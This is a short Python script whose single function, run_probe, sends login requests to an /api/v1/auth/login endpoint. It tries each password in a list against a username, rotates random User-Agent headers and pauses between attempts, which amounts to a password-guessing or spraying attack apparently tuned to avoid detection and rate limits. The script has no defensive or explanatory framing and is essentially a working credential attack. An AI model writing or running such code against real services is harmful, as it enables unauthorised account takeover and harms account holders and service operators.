import random
import time
import requests


def run_probe(endpoint, users, passwords, user_agents):
    for password in passwords:
        for username in users[:1]:
            response = requests.post(
                endpoint + "/api/v1/auth/login",
                json={"username": username, "password": password},
                headers={"User-Agent": random.choice(user_agents)},
                timeout=10,
            )
            print(response.status_code)
            time.sleep(1)
